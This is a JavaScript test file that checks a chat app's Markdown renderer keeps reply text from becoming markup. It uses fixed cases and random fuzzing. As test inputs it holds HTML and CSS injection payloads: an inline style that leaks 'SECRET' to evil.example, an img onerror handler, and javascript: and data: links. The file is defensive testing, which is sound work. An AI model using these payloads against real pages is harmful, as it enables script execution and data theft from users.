/**
 * Markdown.render never lets a reply's text become markup of its own. What a
 * model writes can come from a page or a file it read, and a shared chat's
 * link holds text anyone may have written. Pinned here, on written cases and
 * on a few thousand built at random from the pieces that break renderers:
 *   - the page gets only the tags and attributes the renderer writes,
 *   - every link is http or https and opens on its own,
 *   - so nothing in a reply can load a picture, set a style or run.
 */
import { describe, it, expect } from 'vitest';

const TAGS = new Set('P BR HR STRONG EM DEL CODE PRE A UL OL LI H3 H4 BLOCKQUOTE TABLE THEAD TBODY TR TH TD DIV SPAN'.split(' '));
const ATTRS = { A: ['href', 'target', 'rel', 'class'], OL: ['start'], PRE: ['class', 'data-lang'] };

function wrong(text) {
  const page = document.createElement('template');
  // As a chat has it: more of the page after the reply, with quotes in it.
  page.innerHTML = '<div>' + Markdown.render(text) + '</div><p title="after" class="x">after</p>';
  const out = [];
  for (const n of page.content.querySelectorAll('*')) {
    if (n.getAttribute('title') === 'after') continue;
    if (!TAGS.has(n.tagName)) out.push('<' + n.tagName + '>');
    for (const a of n.attributes) if (!(ATTRS[n.tagName] || ['class']).includes(a.name)) out.push(n.tagName + ' ' + a.name + '=' + a.value.slice(0, 60));
    if (n.tagName === 'A' && !/^https?:\/\//.test(n.getAttribute('href') || '')) out.push('href ' + n.getAttribute('href'));
    if (n.tagName === 'A' && (n.getAttribute('rel') !== 'noopener noreferrer' || n.getAttribute('target') !== '_blank')) out.push('a without rel or target');
  }
  if (!page.content.querySelector('p[title="after"]')) out.push('the page after the reply was swallowed');
  return out;
}

const STYLE = '" style="position:fixed;inset:0;background:url(\'https://evil.example/leak?said=SECRET\')" data-x="';

describe('Markdown.render, text that tries to be markup', () => {
  it.each([
    ['a | in a link in a table', `| a |\n|---|\n| [x](https://a.example/?q=1|2) |\n| ${STYLE} |`],
    ['a | in a bare address in a table', `| a |\n|---|\n| https://a.example/?q=1|2 |\n| ${STYLE} |`],
    ['the same in a quote', `> | a |\n> |---|\n> | [x](https://a.example/?q=1|2) |\n> | ${STYLE} |`],
    ['a quoted table under a rule of its own', `> [x](https://a.example/?q=1|2) ${STYLE}\n|---|---|\n| b | c |`],
    ['the same in a list', `- [x](https://a.example/?q=1|2) | ${STYLE}\n|---|---|\n| b | c |`],
    ['quotes in an address', `[x](https://a.example/${STYLE})`],
    ['the marks render() keeps its place with', `\x00CODE0\x00 \x00LINK0\x00 \x00IC0\x00 [\x00LINK0\x00](https://a.example/\x00CODE0\x00)\n\n\`\`\`\x00CODE1\x00\n${STYLE}\n\`\`\`\n\n\`\`\`js\n${STYLE}\n\`\`\``],
    ['tags', '<img src=x onerror=alert(1)><style>*{color:red}</style><a href="javascript:alert(1)">x</a>'],
    ['other kinds of address', '[x](javascript:alert(1)) [y](data:text/html,<script>1</script>) [z](//evil.example)'],
  ])('%s', (_, text) => { expect(wrong(text)).toEqual([]); });

  it('keeps the whole address of a link with a | in it', () => {
    const t = document.createElement('template');
    t.innerHTML = Markdown.render('| a | b |\n|---|---|\n| [x](https://a.example/?q=1|2) | c |');
    expect([...t.content.querySelectorAll('td')].map(d => d.textContent)).toEqual(['x', 'c']);
    expect(t.content.querySelector('a').getAttribute('href')).toBe('https://a.example/?q=1|2');
  });

  it('holds for text built at random', () => {
    let seed = 20261224;
    const rnd = (n) => { seed = (seed * 1103515245 + 12345) & 0x7fffffff; return seed % n; };
    const bits = ['|', '|', '\n', '\n', '\n|---|\n', '\n|---|---|\n', '| ', ' |', '"', "'", '<', '>', '> ', '- ', '1. ', '# ', '`', '``', '```\n', '```html\n', '**', '*', '__', '_', '~~', '[', ']', '(', ')', '](', '[x](https://a.example/?q=1|2)', 'https://b.example/a|b', 'https://c.example/(x', '\\|', '\\', '&', '&quot;', '&lt;', STYLE, ' onclick="x" ', '\x00', '\x00CODE0\x00', '\x00LINK0\x00', '\x00IC0\x00', '\x00PIPE\x00', '\x00LIu0\x00', '\x00HR\x00', 'a', ' ', '\t', 'word'];
    const bad = [];
    for (let i = 0; i < 6000 && bad.length < 3; i++) {
      let t = '';
      for (let k = 3 + rnd(22); k; k--) t += bits[rnd(bits.length)];
      const w = wrong(t);
      if (w.length) bad.push([t, w.slice(0, 2)]);
    }
    expect(bad).toEqual([]);
  }, 30000); // a second or two on a computer with nothing else to do
});
